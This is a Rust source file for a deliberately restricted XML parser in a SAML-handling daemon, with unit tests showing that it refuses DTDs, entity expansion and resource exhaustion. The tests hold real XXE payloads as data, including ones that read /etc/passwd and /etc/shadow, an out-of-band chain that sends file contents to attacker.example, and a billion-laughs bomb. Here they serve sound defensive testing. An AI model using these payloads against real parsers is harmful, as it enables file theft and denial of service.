//! A deliberately small, XXE-proof XML reader producing a minimal DOM.
//!
//! Everything this daemon parses is pre-authentication attacker input, so the
//! accepted grammar is a strict subset of XML rather than all of it. Anything
//! outside the subset is rejected instead of interpreted:
//!
//! * `<!DOCTYPE>`, processing instructions and comments are refused outright.
//!   No DTD means no entity declarations, no external entities, no expansion
//!   and no network access. Refusing comments also removes the whole
//!   comment-truncation signature-wrapping family (CVE-2017-11427 and kin),
//!   because a canonicalised form and a DOM read can no longer disagree about
//!   where a text node ends.
//! * Only the five predefined entities are honoured. Numeric character
//!   references (`&#…;`) are refused so that "literal character" and
//!   "character reference" can never canonicalise to different bytes for the
//!   same infoset — see `c14n.rs`.
//! * Depth, node count, attribute count and in-scope namespace count are all
//!   bounded, because every one of them is a multiplier on the work an
//!   unauthenticated peer can buy with one megabyte.

use quick_xml::events::Event;
use quick_xml::Reader;

use crate::error::Reject;

/// Nesting limit. Real SAML responses are ~10 deep.
const MAX_DEPTH: usize = 64;
/// Total node limit (elements plus text runs).
///
/// This is the memory bound, not a syntax bound: each element carries its name,
/// its resolved namespace URI and four vectors, so the in-memory DOM costs
/// roughly 200 bytes for a six-byte `<p:x/>` — a ~40x amplification an attacker
/// picks freely inside the 1 MiB frame. A real SAML response is ~50 nodes and
/// the largest thing this parser is ever pointed at, a single-IdP metadata
/// document, is a few hundred; 10k leaves two orders of magnitude of headroom
/// while capping one connection's DOM at ~2 MB.
const MAX_NODES: usize = 10_000;
/// Per-element attribute limit.
const MAX_ATTRS: usize = 64;
/// Namespace declarations in scope at once. Prefix resolution is a linear scan
/// of this, once per element and once per prefixed attribute, so an unbounded
/// scope is quadratic work bought with a nested pile of `xmlns:` declarations.
/// Real documents hold six or so in scope (`saml`, `samlp`, `ds`, `xs`, `xsi`,
/// `ec`); 128 is generous for an IdP that redeclares on every element.
const MAX_SCOPE: usize = 128;

pub(super) const NS_XML: &str = "http://www.w3.org/XML/1998/namespace";

pub(super) type NodeId = usize;

#[derive(Debug)]
pub(super) struct Attr {
    pub prefix: Option<String>,
    pub local: String,
    /// Resolved namespace URI. Unprefixed attributes are in no namespace.
    pub ns: Option<String>,
    pub value: String,
}

#[derive(Debug)]
pub(super) struct Element {
    pub prefix: Option<String>,
    pub local: String,
    pub ns: Option<String>,
    /// Namespace declarations made *on this element*; `None` prefix is the
    /// default namespace. Kept verbatim because canonicalisation needs to know
    /// where each binding was introduced, not merely what is in scope.
    pub ns_decls: Vec<(Option<String>, String)>,
    pub attrs: Vec<Attr>,
    pub children: Vec<NodeId>,
    pub parent: Option<NodeId>,
}

#[derive(Debug)]
pub(super) enum Node {
    Element(Element),
    Text(String),
}

#[derive(Debug)]
pub(super) struct Document {
    nodes: Vec<Node>,
    root: NodeId,
}

impl Document {
    pub(super) fn root(&self) -> NodeId {
        self.root
    }

    pub(super) fn node(&self, id: NodeId) -> Option<&Node> {
        self.nodes.get(id)
    }

    pub(super) fn element(&self, id: NodeId) -> Option<&Element> {
        match self.nodes.get(id) {
            Some(Node::Element(e)) => Some(e),
            _ => None,
        }
    }

    /// Direct child elements matching a namespace/local name.
    pub(super) fn children_named(&self, id: NodeId, ns: &str, local: &str) -> Vec<NodeId> {
        let Some(parent) = self.element(id) else {
            return Vec::new();
        };
        parent
            .children
            .iter()
            .copied()
            .filter(|c| self.is_named(*c, ns, local))
            .collect()
    }

    /// The single direct child element with this name, or `None` if there are
    /// zero or more than one. Ambiguity is never resolved by picking the first.
    pub(super) fn child_named(&self, id: NodeId, ns: &str, local: &str) -> Option<NodeId> {
        let found = self.children_named(id, ns, local);
        match found.len() {
            1 => found.first().copied(),
            _ => None,
        }
    }

    pub(super) fn is_named(&self, id: NodeId, ns: &str, local: &str) -> bool {
        match self.element(id) {
            Some(e) => e.local == local && e.ns.as_deref() == Some(ns),
            None => false,
        }
    }

    /// Value of an unprefixed attribute (SAML puts all of its attributes,
    /// including `ID` and the timestamps, in no namespace).
    pub(super) fn attr(&self, id: NodeId, local: &str) -> Option<&str> {
        let e = self.element(id)?;
        e.attrs
            .iter()
            .find(|a| a.ns.is_none() && a.local == local)
            .map(|a| a.value.as_str())
    }

    /// Concatenated text of an element, or `None` if it has element children.
    /// Requiring text-only guarantees the returned string is the element's
    /// whole content and not one fragment of it.
    pub(super) fn text(&self, id: NodeId) -> Option<String> {
        let e = self.element(id)?;
        let mut out = String::new();
        for c in &e.children {
            match self.nodes.get(*c) {
                Some(Node::Text(t)) => out.push_str(t),
                _ => return None,
            }
        }
        Some(out)
    }

    /// Trimmed text content, rejected when empty.
    pub(super) fn text_trimmed(&self, id: NodeId) -> Option<String> {
        let t = self.text(id)?;
        let t = t.trim();
        if t.is_empty() {
            None
        } else {
            Some(t.to_owned())
        }
    }

    /// Every element in the document, in document order.
    pub(super) fn elements(&self) -> impl Iterator<Item = NodeId> + '_ {
        (0..self.nodes.len()).filter(|id| matches!(self.nodes.get(*id), Some(Node::Element(_))))
    }
}

/// Parse UTF-8 XML into the DOM, or reject.
pub(super) fn parse(input: &[u8]) -> Result<Document, Reject> {
    let text = std::str::from_utf8(input).map_err(|_| Reject::Malformed)?;
    let text = text.strip_prefix('\u{feff}').unwrap_or(text);

    let mut reader = Reader::from_str(text);
    let cfg = reader.config_mut();
    cfg.expand_empty_elements = true;
    cfg.check_end_names = true;
    cfg.allow_unmatched_ends = false;
    cfg.allow_dangling_amp = false;
    cfg.trim_text(false);

    let mut nodes: Vec<Node> = Vec::new();
    // Open elements, and the namespace bindings in scope (later entries shadow
    // earlier ones). Both are unwound on every end tag.
    let mut open: Vec<NodeId> = Vec::new();
    let mut scope: Vec<(Option<String>, String)> = Vec::new();
    let mut scope_marks: Vec<usize> = Vec::new();
    let mut root: Option<NodeId> = None;

    loop {
        let event = reader.read_event().map_err(|_| Reject::Malformed)?;
        match event {
            Event::Eof => break,
            // An XML declaration belongs before the root and nowhere else; one
            // in the middle of a document is a processing instruction wearing a
            // hat, and those are refused below.
            Event::Decl(_) => {
                if root.is_some() {
                    return Err(Reject::Malformed);
                }
            }
            // DTDs, PIs and comments are outside the accepted grammar.
            Event::DocType(_) | Event::PI(_) | Event::Comment(_) => return Err(Reject::Malformed),
            Event::Start(e) | Event::Empty(e) => {
                if root.is_some() && open.is_empty() {
                    return Err(Reject::Malformed); // second root element
                }
                if open.len() >= MAX_DEPTH || nodes.len() >= MAX_NODES {
                    return Err(Reject::Malformed);
                }

                let raw_name = e.name();
                let name = std::str::from_utf8(raw_name.as_ref()).map_err(|_| Reject::Malformed)?;
                let (prefix, local) = split_qname(name)?;

                let mut ns_decls: Vec<(Option<String>, String)> = Vec::new();
                let mut raw_attrs: Vec<(Option<String>, String, String)> = Vec::new();
                let mut attrs_iter = e.attributes();
                attrs_iter.with_checks(true);
                for a in attrs_iter {
                    let a = a.map_err(|_| Reject::Malformed)?;
                    if ns_decls.len() + raw_attrs.len() >= MAX_ATTRS {
                        return Err(Reject::Malformed);
                    }
                    let key = std::str::from_utf8(a.key.as_ref()).map_err(|_| Reject::Malformed)?;
                    // Numeric character references would make the "literal char
                    // vs char ref" distinction unrecoverable after unescaping,
                    // and therefore make canonicalisation ambiguous.
                    if a.value.windows(2).any(|w| w == b"&#") {
                        return Err(Reject::Malformed);
                    }
                    // `normalized_value` is the non-deprecated name, but it
                    // applies XML attribute-value normalization *as well as*
                    // unescaping, and this parser normalizes explicitly one line
                    // below (normalize_attr_value, which the c14n differential
                    // suite checks against libxml2). Swapping it would change what
                    // an attribute means in a pre-authentication validator.
                    #[allow(deprecated)]
                    let value = a.unescape_value().map_err(|_| Reject::Malformed)?;
                    let value = normalize_attr_value(&value);

                    if key == "xmlns" {
                        ns_decls.push((None, value));
                    } else if let Some(p) = key.strip_prefix("xmlns:") {
                        // XML 1.0 forbids undeclaring a prefix, and the `xml`
                        // and `xmlns` prefixes are reserved.
                        if p.is_empty() || value.is_empty() || p == "xmlns" {
                            return Err(Reject::Malformed);
                        }
                        if p == "xml" && value != NS_XML {
                            return Err(Reject::Malformed);
                        }
                        ns_decls.push((Some(p.to_owned()), value));
                    } else {
                        let (ap, al) = split_qname(key)?;
                        raw_attrs.push((ap, al, value));
                    }
                }

                if has_duplicate_prefix(&ns_decls) {
                    return Err(Reject::Malformed);
                }
                if scope.len() + ns_decls.len() > MAX_SCOPE {
                    return Err(Reject::Malformed);
                }

                scope_marks.push(scope.len());
                scope.extend(ns_decls.iter().cloned());

                let ns = match &prefix {
                    Some(p) => Some(resolve(&scope, p).ok_or(Reject::Malformed)?),
                    None => lookup_default(&scope).filter(|u| !u.is_empty()),
                };
                let mut attrs = Vec::with_capacity(raw_attrs.len());
                for (ap, al, value) in raw_attrs {
                    let ans = match &ap {
                        Some(p) => Some(resolve(&scope, p).ok_or(Reject::Malformed)?),
                        None => None,
                    };
                    attrs.push(Attr {
                        prefix: ap,
                        local: al,
                        ns: ans,
                        value,
                    });
                }
                // Two attributes with different prefixes bound to the same URI
                // are the same attribute; that is not well formed.
                for i in 1..attrs.len() {
                    if attrs[..i]
                        .iter()
                        .any(|p| p.ns == attrs[i].ns && p.local == attrs[i].local)
                    {
                        return Err(Reject::Malformed);
                    }
                }

                let id = nodes.len();
                nodes.push(Node::Element(Element {
                    prefix,
                    local,
                    ns,
                    ns_decls,
                    attrs,
                    children: Vec::new(),
                    parent: open.last().copied(),
                }));
                if let Some(parent) = open.last() {
                    match nodes.get_mut(*parent) {
                        Some(Node::Element(p)) => p.children.push(id),
                        _ => return Err(Reject::Internal),
                    }
                } else {
                    root = Some(id);
                }
                open.push(id);
            }
            Event::End(_) => {
                if open.pop().is_none() {
                    return Err(Reject::Malformed);
                }
                match scope_marks.pop() {
                    Some(mark) => scope.truncate(mark),
                    None => return Err(Reject::Internal),
                }
            }
            Event::Text(t) => {
                let s = t.xml10_content().map_err(|_| Reject::Malformed)?;
                push_text(&mut nodes, &open, &s)?;
            }
            Event::CData(c) => {
                let s = c.xml10_content().map_err(|_| Reject::Malformed)?;
                push_text(&mut nodes, &open, &s)?;
            }
            Event::GeneralRef(r) => {
                let name = r.decode().map_err(|_| Reject::Malformed)?;
                let ch = match name.as_ref() {
                    "amp" => "&",
                    "lt" => "<",
                    "gt" => ">",
                    "quot" => "\"",
                    "apos" => "'",
                    _ => return Err(Reject::Malformed),
                };
                push_text(&mut nodes, &open, ch)?;
            }
        }
    }

    if !open.is_empty() {
        return Err(Reject::Malformed);
    }
    let root = root.ok_or(Reject::Malformed)?;
    Ok(Document { nodes, root })
}

/// Text is only permitted inside an element; outside the root only whitespace
/// is legal and it is discarded.
fn push_text(nodes: &mut Vec<Node>, open: &[NodeId], s: &str) -> Result<(), Reject> {
    let Some(parent) = open.last() else {
        return if s.trim().is_empty() {
            Ok(())
        } else {
            Err(Reject::Malformed)
        };
    };
    if s.is_empty() {
        return Ok(());
    }
    if nodes.len() >= MAX_NODES {
        return Err(Reject::Malformed);
    }
    let id = nodes.len();
    nodes.push(Node::Text(s.to_owned()));
    match nodes.get_mut(*parent) {
        Some(Node::Element(p)) => p.children.push(id),
        _ => return Err(Reject::Internal),
    }
    Ok(())
}

fn split_qname(name: &str) -> Result<(Option<String>, String), Reject> {
    match name.split_once(':') {
        Some((p, l)) => {
            if p.is_empty() || l.is_empty() || l.contains(':') {
                return Err(Reject::Malformed);
            }
            Ok((Some(p.to_owned()), l.to_owned()))
        }
        None => {
            if name.is_empty() {
                return Err(Reject::Malformed);
            }
            Ok((None, name.to_owned()))
        }
    }
}

/// Deliberately redundant with `attrs_iter.with_checks(true)` above, which
/// already refuses a repeated attribute name -- and `xmlns:p` has exactly one
/// spelling, so quick-xml gets there first for every input. That makes this
/// unreachable today and a surviving mutant in `cargo mutants`, which is the
/// honest cost of keeping it: it is the only thing that would still hold the
/// invariant if that one boolean were ever turned off, and two bindings for one
/// prefix have no defined winner, so picking either would be this parser
/// inventing an infoset the signer never had.
fn has_duplicate_prefix(decls: &[(Option<String>, String)]) -> bool {
    (1..decls.len()).any(|i| decls[..i].iter().any(|d| d.0 == decls[i].0))
}

fn resolve(scope: &[(Option<String>, String)], prefix: &str) -> Option<String> {
    if prefix == "xml" {
        return Some(NS_XML.to_owned());
    }
    scope
        .iter()
        .rev()
        .find(|(p, _)| p.as_deref() == Some(prefix))
        .map(|(_, u)| u.clone())
}

fn lookup_default(scope: &[(Option<String>, String)]) -> Option<String> {
    scope
        .iter()
        .rev()
        .find(|(p, _)| p.is_none())
        .map(|(_, u)| u.clone())
}

/// XML attribute-value normalisation for CDATA attributes: end-of-line
/// normalisation, then tab/newline collapse to a single space. Character
/// references, which would survive this step in a conforming parser, are
/// rejected before we get here, so this is unambiguous.
fn normalize_attr_value(value: &str) -> String {
    let mut out = String::with_capacity(value.len());
    let mut chars = value.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '\r' => {
                if chars.peek() == Some(&'\n') {
                    chars.next();
                }
                out.push(' ');
            }
            '\n' | '\t' => out.push(' '),
            _ => out.push(c),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    const NS_A: &str = "urn:a";

    #[track_caller]
    fn rejected(input: &[u8]) {
        assert!(
            matches!(parse(input), Err(Reject::Malformed)),
            "expected rejection for {:?}",
            String::from_utf8_lossy(input)
        );
    }

    #[test]
    fn parses_namespaces_and_text() {
        let doc = parse(br#"<a:r xmlns:a="urn:a"><a:c k="v">hi</a:c></a:r>"#).unwrap();
        let root = doc.root();
        assert!(doc.is_named(root, NS_A, "r"));
        let c = doc.child_named(root, NS_A, "c").unwrap();
        assert_eq!(doc.attr(c, "k"), Some("v"));
        assert_eq!(doc.text(c).as_deref(), Some("hi"));
    }

    #[test]
    fn rejects_doctype_and_entities() {
        rejected(br#"<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>"#);
        rejected(b"<r>&custom;</r>");
    }

    #[test]
    fn rejects_every_shape_of_external_entity() {
        // No DTD is processed at all, so none of these can name a resource, let
        // alone open one. Nothing here reaches a file or the network even if the
        // rejection were removed — the parser has no resolver — but the DOCTYPE
        // refusal is the property being locked in.
        for payload in [
            &br#"<!DOCTYPE r SYSTEM "http://attacker.example/evil.dtd"><r/>"#[..],
            &br#"<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/shadow">]><r>&x;</r>"#[..],
            &br#"<!DOCTYPE r [<!ENTITY % p SYSTEM "http://attacker.example/p.dtd"> %p;]><r/>"#[..],
            &br#"<!DOCTYPE r [<!ENTITY x PUBLIC "-//x" "file:///proc/self/environ">]><r>&x;</r>"#[..],
            // The classic out-of-band exfiltration parameter-entity chain.
            &br#"<!DOCTYPE r [<!ENTITY % a SYSTEM "file:///etc/passwd"><!ENTITY % b "<!ENTITY &#x25; c SYSTEM 'http://attacker.example/?%a;'>">%b;%c;]><r/>"#[..],
        ] {
            rejected(payload);
        }
    }

    #[test]
    fn rejects_billion_laughs() {
        // Nine levels of tenfold expansion: a billion characters if any of it
        // were ever expanded. It is refused at the DOCTYPE, before the entity
        // declarations are even read.
        let mut dtd = String::from(r#"<!ENTITY lol "lol">"#);
        for i in 1..10 {
            dtd.push_str(&format!(
                r#"<!ENTITY lol{i} "{}">"#,
                format!("&lol{};", i - 1).repeat(10)
            ));
        }
        let bomb = format!(r#"<!DOCTYPE r [{dtd}]><r>&lol9;</r>"#);
        rejected(bomb.as_bytes());
        // The same thing with the declarations in an external subset.
        rejected(br#"<!DOCTYPE r SYSTEM "bomb.dtd"><r>&lol9;</r>"#);
    }

    #[test]
    fn rejects_an_xml_declaration_that_is_not_at_the_start() {
        rejected(br#"<r><?xml version="1.0"?></r>"#);
        rejected(br#"<r/><?xml version="1.0"?>"#);
        // The legitimate one still parses.
        assert!(parse(br#"<?xml version="1.0" encoding="UTF-8"?><r/>"#).is_ok());
    }

    #[test]
    fn rejects_more_nodes_than_the_dom_budget() {
        // Absolute figures rather than `MAX_NODES`, because the property is that
        // the ceiling is *low*, not merely that one exists: 80 KiB of input must
        // not be allowed to become several megabytes of DOM. A real SAML
        // response is ~50 nodes, so a thousand still has to parse.
        assert!(parse(format!("<r>{}</r>", "<a/>".repeat(1_000)).as_bytes()).is_ok());
        rejected(format!("<r>{}</r>", "<a/>".repeat(20_000)).as_bytes());
    }

    #[test]
    fn rejects_an_unbounded_namespace_scope() {
        // 32 levels — comfortably inside the depth limit — each adding 16
        // namespace declarations, so only a bound on the in-scope count can
        // refuse it. Every element name and prefixed attribute below is resolved
        // by a linear scan of that scope, which is where the quadratic goes.
        let mut deep = String::new();
        for i in 0..32 {
            deep.push_str(&format!("<e{i}"));
            for j in 0..16 {
                deep.push_str(&format!(r#" xmlns:p{i}_{j}="urn:{i}:{j}""#));
            }
            deep.push('>');
        }
        deep.push_str("<p0_0:leaf/>");
        for i in (0..32).rev() {
            deep.push_str(&format!("</e{i}>"));
        }
        rejected(deep.as_bytes());

        // A realistic document that redeclares the same prefixes at every level
        // is unaffected.
        let mut nested = String::new();
        for i in 0..12 {
            nested.push_str(&format!(
                r#"<e{i} xmlns:saml="urn:a" xmlns:ds="urn:b" xmlns:xsi="urn:c">"#
            ));
        }
        for i in (0..12).rev() {
            nested.push_str(&format!("</e{i}>"));
        }
        assert!(parse(nested.as_bytes()).is_ok());
    }

    #[test]
    fn rejects_more_attributes_than_the_per_element_limit() {
        // SAML's busiest element carries eight attributes; 256 is not a document
        // this daemon has any reason to accept.
        let attrs: String = (0..256).map(|i| format!(r#" a{i}="1""#)).collect();
        rejected(format!("<r{attrs}/>").as_bytes());
    }

    #[test]
    fn rejects_comments_pis_and_numeric_refs() {
        rejected(b"<r>a<!--x-->b</r>");
        rejected(b"<r><?php ?></r>");
        rejected(br#"<r a="&#65;"/>"#);
    }

    #[test]
    fn rejects_unbound_prefix_and_bad_nesting() {
        rejected(b"<a:r/>");
        rejected(b"<r><c></r></c>");
        rejected(b"<r></r><s></s>");
        rejected(b"<r>");
    }

    #[test]
    fn rejects_excessive_depth() {
        rejected("<r>".repeat(MAX_DEPTH + 2).as_bytes());
    }

    #[test]
    fn rejects_duplicate_attributes_including_by_namespace() {
        rejected(br#"<r a="1" a="2"/>"#);
        rejected(br#"<r xmlns:p="urn:a" xmlns:q="urn:a" p:a="1" q:a="2"/>"#);
    }

    /// Namespace-declaration guards, one case per guard.
    ///
    /// Each of these survived mutation before it existed. They matter more than
    /// their size suggests: canonicalisation reads `ns_decls` verbatim to decide
    /// what to emit, so a malformed or reserved declaration that the parser lets
    /// through is a declaration the signer and the verifier can disagree about.
    #[test]
    fn malformed_namespace_declarations_are_refused() {
        // Empty prefix: `xmlns:` names nothing.
        rejected(br#"<r xmlns:="urn:a"/>"#);
        // Empty value: XML 1.0 forbids undeclaring a prefix.
        rejected(br#"<r xmlns:p=""><p:c/></r>"#);
        // `xmlns` is reserved and may never be bound.
        rejected(br#"<r xmlns:xmlns="urn:a"/>"#);
        // `xml` is reserved to its own URI and may not be rebound...
        rejected(br#"<r xmlns:xml="urn:wrong"/>"#);
        // ...but binding it to the correct URI is legal and must still parse.
        assert!(parse(br#"<r xmlns:xml="http://www.w3.org/XML/1998/namespace"/>"#).is_ok());
    }

    #[test]
    fn a_prefix_declared_twice_on_one_element_is_refused() {
        // Pins the behaviour, not the layer that produces it: quick-xml's
        // duplicate-attribute check refuses these before `has_duplicate_prefix`
        // is consulted (see the note on that function), so the guard itself is
        // redundant and its mutant survives. What must never change is that the
        // document is refused rather than resolved to an arbitrary binding.
        rejected(br#"<r xmlns:p="urn:a" xmlns:p="urn:b"><p:c/></r>"#);
        rejected(br#"<r xmlns="urn:a" xmlns="urn:b"/>"#);
        assert!(parse(br#"<r xmlns:p="urn:a" xmlns:q="urn:b"><p:c/><q:d/></r>"#).is_ok());
    }

    #[test]
    fn qualified_names_are_refused_unless_they_have_exactly_one_colon() {
        for bad in [
            &b"<:r/>"[..],       // empty prefix
            &b"<r:/>"[..],       // empty local name
            &b"<a:b:c/>"[..],    // two colons
        ] {
            rejected(bad);
        }
        // ...and the same rules on an attribute name, which is a separate call.
        rejected(br#"<r xmlns:p="urn:a" p:="1"/>"#);
        rejected(br#"<r xmlns:p="urn:a" p:a:b="1"/>"#);
    }

    #[test]
    fn an_empty_default_namespace_leaves_elements_in_no_namespace() {
        // `lookup_default` is filtered on non-empty, so an undeclared default
        // means "no namespace" rather than "the empty namespace URI". Mutation
        // could drop that filter and every unprefixed element would silently
        // acquire a namespace of "".
        let doc = parse(br#"<r xmlns="urn:d"><c xmlns=""><d/></c></r>"#).expect("parses");
        let root = doc.root();
        assert!(doc.is_named(root, "urn:d", "r"));
        let c = doc.element(root).expect("root").children[0];
        assert_eq!(doc.element(c).expect("c").ns, None, "xmlns=\"\" is no namespace");
        let d = doc.element(c).expect("c").children[0];
        assert_eq!(doc.element(d).expect("d").ns, None, "and it is inherited");
    }

    #[test]
    fn the_root_is_the_document_element_and_has_no_parent() {
        // `Document::root` survives being replaced with `Default::default()`,
        // and that mutant is genuinely equivalent: nothing is pushed to `nodes`
        // before the root element -- an XML declaration creates no node, a
        // DOCTYPE is refused, and text outside the root is either whitespace
        // (discarded) or an error -- so the root is always node 0 and no input
        // can tell the two forms apart. This pins the property that matters
        // instead: `root()` names the document element, whatever its index.
        let doc = parse(br#"<?xml version="1.0"?><r:top xmlns:r="urn:r"><c/></r:top>"#)
            .expect("parses");
        assert!(doc.is_named(doc.root(), "urn:r", "top"));
        assert_eq!(doc.element(doc.root()).expect("root").parent, None);
        assert_eq!(doc.element(doc.root()).expect("root").children.len(), 1);
    }

    #[test]
    fn predefined_entities_are_honoured() {
        let doc = parse(b"<r>a&amp;b&lt;c</r>").unwrap();
        assert_eq!(doc.text(doc.root()).as_deref(), Some("a&b<c"));
    }

    #[test]
    fn attribute_values_are_normalized() {
        let doc = parse(b"<r a=\"x\ty\nz\"/>").unwrap();
        assert_eq!(doc.attr(doc.root(), "a"), Some("x y z"));
    }

    #[test]
    fn text_of_a_mixed_element_is_refused_wholesale() {
        // Never return "the first half" of an element's content.
        let doc = parse(b"<r>a<c/>b</r>").unwrap();
        assert_eq!(doc.text(doc.root()), None);
    }
}
